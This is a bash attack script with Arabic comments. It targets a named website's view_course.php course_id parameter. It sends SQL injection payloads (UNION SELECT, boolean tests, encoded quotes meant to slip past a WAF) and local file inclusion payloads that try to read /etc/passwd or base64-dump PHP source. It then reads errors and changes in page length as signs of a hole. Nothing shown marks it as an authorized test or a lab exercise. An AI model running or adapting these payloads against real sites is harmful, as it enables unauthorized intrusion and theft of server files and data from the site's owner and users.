#!/bin/bash
SITE="https://mohamed-saad-elmomaiz.com"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

echo "=== 1. اختبار الاستجابة العادية (للمقارنة) ==="
NORMAL=$(curl -s -A "$UA" "$SITE/view_course.php?course_id=28")
echo "طول الصفحة العادية: $(echo "$NORMAL" | wc -c)"

echo -e "\n=== 2. ضرب باراميتر course_id بأنواع مختلفة من SQLi ==="
# نستخدم تشفير URL عشان نتجاوز الـ WAF
PAYLOADS=(
  "28'"
  "28 AND 1=1"
  "28 AND 1=2"
  "28%27%20OR%20%271%27=%271"
  "28 UNION SELECT 1,2,3,4,5,6,7,8,9,10--"
  "28 UNION SELECT 1,2,3--"
)

for payload in "${PAYLOADS[@]}"; do
    echo "--- جاري فحص البايلود: $payload ---"
    RESP=$(curl -s -A "$UA" "$SITE/view_course.php?course_id=$payload")
    LEN=$(echo "$RESP" | wc -c)
    
    # إذا طول الصفحة تغير، أو ظهر خطأ، يعني في ثغرة
    if echo "$RESP" | grep -iE "SQL syntax|mysqli|PDOException|Warning.*mysql|Fatal error|Uncaught" > /dev/null; then
        echo "[!!!] ثغرة SQLi صريحة!"
        echo "$RESP" | grep -iE "SQL syntax|mysqli|PDOException" | head -3
    elif [ "$LEN" != "$(echo "$NORMAL" | wc -c)" ]; then
        echo "[!] طول الصفحة تغير! (من $(( $(echo "$NORMAL" | wc -c) )) إلى $LEN) -> احتمال ثغرة Blind SQLi"
    else
        echo "لا تغيير."
    fi
done

echo -e "\n=== 3. فحص ثغرة LFI (تضمين الملفات المحلية) ==="
# نجرب نقرأ ملف /etc/passwd
LFI_PAYLOADS=(
  "../../../../etc/passwd"
  "php://filter/convert.base64-encode/resource=index"
  "....//....//....//etc/passwd"
)

for lfi in "${LFI_PAYLOADS[@]}"; do
    echo "--- جاري فحص LFI: $lfi ---"
    RESP=$(curl -s -A "$UA" "$SITE/view_course.php?course_id=$lfi")
    if echo "$RESP" | grep -qE "root:x:|www-data:|PD9waHA"; then
        echo "[!!!] ثغرة LFI مفتوحة!"
        echo "$RESP" | head -c 300
    fi
done
